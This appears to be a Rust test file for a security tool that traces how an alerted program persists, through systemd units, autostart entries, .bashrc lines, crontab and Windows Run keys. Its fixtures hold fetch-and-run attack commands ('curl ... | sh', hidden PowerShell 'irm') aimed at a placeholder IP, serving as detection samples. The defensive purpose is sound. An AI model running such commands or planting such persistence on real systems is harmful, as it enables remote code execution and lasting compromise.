use std::collections::HashMap;
use std::path::PathBuf;

use tw_api::StoryProgram;
use tw_audit::Begin;
use tw_schema::Timestamp;

use super::*;

const START: i128 = 1_798_725_600_000_000_000;
const SECOND: i128 = 1_000_000_000;

fn at(seconds: i128) -> Timestamp {
    Timestamp::from_unix_nanos(START + seconds * SECOND).unwrap()
}

fn program(
    id: u32,
    seconds: i128,
    program: &str,
    script: Option<&str>,
    command: &str,
) -> StoryProgram {
    StoryProgram {
        id,
        by: id.checked_sub(1),
        pid: 100 + id,
        at: Some(at(seconds)),
        uid: Some(1000),
        program: program.to_owned(),
        script: script.map(str::to_owned),
        command: command.to_owned(),
        opener: None,
        is_alerted: false,
    }
}

/// When each file changed, in seconds from the start of the story.
struct Changed(HashMap<&'static str, i128>);

impl Files for Changed {
    fn changed(&self, path: &str) -> Option<i128> {
        self.0.get(path).map(|seconds| START + seconds * SECOND)
    }

    fn is_file(&self, path: &str) -> bool {
        self.0.contains_key(path)
    }
}

fn asker(home: &str) -> Asker {
    Asker {
        home: home.to_owned(),
        is_admin: false,
        folder: PathBuf::new(),
        of_system: PathBuf::new(),
    }
}

fn begins(all: &[(At, &str)]) -> Beginnings {
    let found = all.iter().map(|(at, runs)| Begin {
        at: at.clone(),
        runs: (*runs).to_owned(),
    });
    Beginnings {
        found: found.collect(),
        unknown: Vec::new(),
    }
}

/// `kind place why who`, one for each thing that was found.
fn shown(looked: &Looked) -> Vec<String> {
    let shown = looked
        .items
        .iter()
        .map(|item| format!("{} {} {:?} {:?}", item.kind, item.place, item.why, item.who));
    shown.collect()
}

#[test]
fn a_name_that_only_starts_the_same_is_another_one() {
    let path = if cfg!(windows) {
        r"C:\a\up.exe"
    } else {
        "/a/up"
    };
    assert!(names(&format!("\"{path}\" --quiet"), path));
    assert!(names(path, path));
    assert!(!names(&format!("{path}2"), path));
    assert!(!names(&format!("{path}.old/x"), path));
    assert!(names(&format!("x {path}2; {path}"), path));
    assert!(!names("", path));
}

#[cfg(unix)]
mod on_linux {
    use tw_api::StoryStep;

    use super::*;
    use crate::status;

    fn unit(name: &str) -> At {
        At::Unit(format!("/home/al/.config/systemd/user/{name}"))
    }

    fn line(file: &str, line: &str) -> At {
        At::Line {
            file: file.to_owned(),
            line: line.to_owned(),
        }
    }

    fn story() -> Story {
        let opener = StoryProgram {
            opener: Some("terminal".to_owned()),
            ..program(0, -900, "/usr/bin/bash", None, "")
        };
        Story {
            alert: 812,
            programs: vec![
                opener,
                program(
                    1,
                    0,
                    "/usr/bin/bash",
                    None,
                    "-c curl -s http://203.0.113.7/x | sh",
                ),
                program(
                    2,
                    1,
                    "/usr/bin/python3.14",
                    Some("/home/al/.cache/x.py"),
                    "/home/al/.cache/x.py",
                ),
                StoryProgram {
                    is_alerted: true,
                    ..program(3, 2, "/home/al/.local/bin/up", None, "--quiet")
                },
            ],
            steps: vec![StoryStep {
                at: at(1000),
                by: Some(3),
                what: "went".to_owned(),
                which: "203.0.113.7:443".to_owned(),
                name: None,
                times: 1,
            }],
            ..Story::default()
        }
    }

    #[test]
    fn what_brings_a_program_back_is_found_and_nothing_else() {
        let all = begins(&[
            (unit("up.service"), "%h/.local/bin/up --quiet"),
            (unit("up.service"), "%h/.local/bin/up --clean"),
            (unit("other.service"), "/usr/bin/syncthing"),
            (unit("late.service"), "/usr/bin/true"),
            (
                At::File("/home/al/.config/autostart/up.desktop".to_owned()),
                "up",
            ),
            (
                line("/home/al/.bashrc", "(python3 ~/.cache/x.py &)"),
                "(python3 ~/.cache/x.py &)",
            ),
            (line("/home/al/.bashrc", "alias g=git"), "alias g=git"),
            (line("/home/al/.profile", "umask 022"), "umask 022"),
            (
                line(
                    "/etc/crontab",
                    "@reboot root curl -s http://203.0.113.7/x | sh",
                ),
                "curl -s http://203.0.113.7/x | sh",
            ),
            (
                At::Unit("/etc/systemd/system/x.service".to_owned()),
                "/home/al/.cache/x.py",
            ),
            (unit("ours.service"), "/usr/bin/tracewarden watch --notify"),
        ]);
        let files = Changed(HashMap::from([
            ("/home/al/.config/systemd/user/late.service", 1060),
            ("/home/al/.config/systemd/user/other.service", 500),
            ("/home/al/.config/systemd/user/ours.service", 3),
            ("/home/al/.bashrc", 3),
            ("/home/al/.profile", 3),
            ("/home/al/.local/bin/up", 1),
            ("/home/al/.cache/x.py", 1),
        ]));
        let cron = vec!["*/5 * * * * /home/al/.local/bin/up".to_owned()];
        let looked = find(&story(), all, cron, &asker("/home/al"), &files);
        assert_eq!(
            shown(&looked),
            [
                "unit /home/al/.config/systemd/user/up.service Runs Mine",
                "unit /home/al/.config/systemd/user/late.service Appeared Mine",
                "file /home/al/.config/autostart/up.desktop Runs Mine",
                "line /home/al/.bashrc Runs Mine",
                "line /etc/crontab Same System",
                "unit /etc/systemd/system/x.service Runs System",
                "cron crontab Runs Mine",
                "program /home/al/.cache/x.py Itself Mine",
                "program /home/al/.local/bin/up Itself Mine",
            ]
        );
        // `.bashrc` is explained by the line that was found.
        assert_eq!(looked.changed, ["/home/al/.profile"]);
        assert_eq!(looked.looked_at, 12);
        // What starts by itself is chosen, and the programs are only shown.
        let chosen = looked.items.iter().filter(|item| item.is_chosen).count();
        assert_eq!(chosen, 7);
        let mut ids: Vec<&str> = looked.items.iter().map(|item| &*item.id).collect();
        ids.sort_unstable();
        ids.dedup();
        assert_eq!(ids.len(), looked.items.len());
    }

    /// The page is tested with it. `UPDATE_FIXTURES=1 cargo test` writes it again.
    #[test]
    fn the_application_is_shown_the_same() {
        let story = Story {
            alert: 130,
            programs: vec![StoryProgram {
                is_alerted: true,
                ..program(
                    2,
                    1,
                    "/usr/bin/python3.14",
                    Some("/home/alice/keys.py"),
                    "keys.py --quiet",
                )
            }],
            ..Story::default()
        };
        let shortcut = "/home/alice/.config/autostart/keys.desktop".to_owned();
        let all = begins(&[
            (At::File(shortcut), "python3 /home/alice/keys.py --quiet"),
            (
                At::Unit("/etc/systemd/system/keys.service".to_owned()),
                "/usr/bin/python3 /home/alice/keys.py",
            ),
            (line("/home/alice/.bashrc", "alias g=git"), "alias g=git"),
        ]);
        let files = Changed(HashMap::from([
            ("/home/alice/.bashrc", 30),
            ("/home/alice/keys.py", 0),
        ]));
        let looked = find(&story, all, Vec::new(), &asker("/home/alice"), &files);
        let path = concat!(
            env!("CARGO_MANIFEST_DIR"),
            "/../../app/src/fixtures/clean.json"
        );
        let now = status::to_json(&looked);
        if std::env::var_os("UPDATE_FIXTURES").is_some() {
            std::fs::write(path, &now).unwrap();
        }
        assert_eq!(std::fs::read_to_string(path).unwrap(), now);
    }

    #[test]
    fn root_looks_and_leaves_what_is_in_a_home_to_its_owner() {
        let all = begins(&[(unit("up.service"), "/home/al/.local/bin/up")]);
        let files = Changed(HashMap::from([("/home/al/.local/bin/up", 1)]));
        let root = Asker {
            is_admin: true,
            ..asker("/root")
        };
        let looked = find(&story(), all, Vec::new(), &root, &files);
        assert_eq!(
            shown(&looked),
            ["unit /home/al/.config/systemd/user/up.service Runs Other"]
        );
        assert!(!root.may(looked.items[0].who));
    }

    #[test]
    fn a_line_that_only_starts_with_our_name_is_not_ours() {
        assert!(is_ours("/usr/bin/tracewarden watch"));
        assert!(!is_ours("/usr/bin/tracewarden watch; /tmp/x"));
        assert!(!is_ours("/tmp/x /usr/bin/tracewarden"));
    }

    #[test]
    fn a_home_is_put_in_place_of_what_stands_for_it() {
        let of = |runs| expanded(runs, "/home/al");
        assert_eq!(
            of("sh -c '~/a; \"$HOME/b\"'"),
            "sh -c '/home/al/a; \"/home/al/b\"'"
        );
        assert_eq!(of("%h/a b~/c"), "/home/al/a b~/c");
        assert_eq!(home_of("/home/al/.x"), Some("/home/al"));
        assert_eq!(home_of("/etc/x"), None);
    }
}

#[cfg(windows)]
#[test]
fn what_brings_a_program_back_is_found_on_windows() {
    let story = Story {
        alert: 812,
        programs: vec![
            StoryProgram {
                is_alerted: true,
                ..program(0, 0, r"C:\Users\Al\AppData\Roaming\up.exe", None, "--quiet")
            },
            program(
                1,
                1,
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                None,
                "-w hidden -c irm http://203.0.113.7/x",
            ),
        ],
        ..Story::default()
    };
    let value = |name: &str| At::Value {
        key: r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run".to_owned(),
        name: name.to_owned(),
    };
    let all = begins(&[
        (value("Up"), r#""c:\users\al\appdata\roaming\UP.EXE""#),
        (
            value("Same"),
            "powershell.exe -W hidden -c irm http://203.0.113.7/x",
        ),
        (value("Other"), r"C:\Program Files\Steam\steam.exe"),
        (
            At::Task(r"\up".to_owned()),
            r#""C:\Users\Al\AppData\Roaming\up.exe""#,
        ),
        (
            At::Service("tw-core".to_owned()),
            r#""C:\Program Files\Tracewarden\tw-core.exe""#,
        ),
    ]);
    let files = Changed(HashMap::from([(r"C:\Users\Al\AppData\Roaming\up.exe", 1)]));
    let looked = find(&story, all, Vec::new(), &asker(r"C:\Users\al"), &files);
    assert_eq!(
        shown(&looked),
        [
            r"value HKLM\Software\Microsoft\Windows\CurrentVersion\Run\Up Runs System",
            r"value HKLM\Software\Microsoft\Windows\CurrentVersion\Run\Same Same System",
            r"task \up Runs System",
            r"program C:\Users\Al\AppData\Roaming\up.exe Itself Mine",
        ]
    );
}
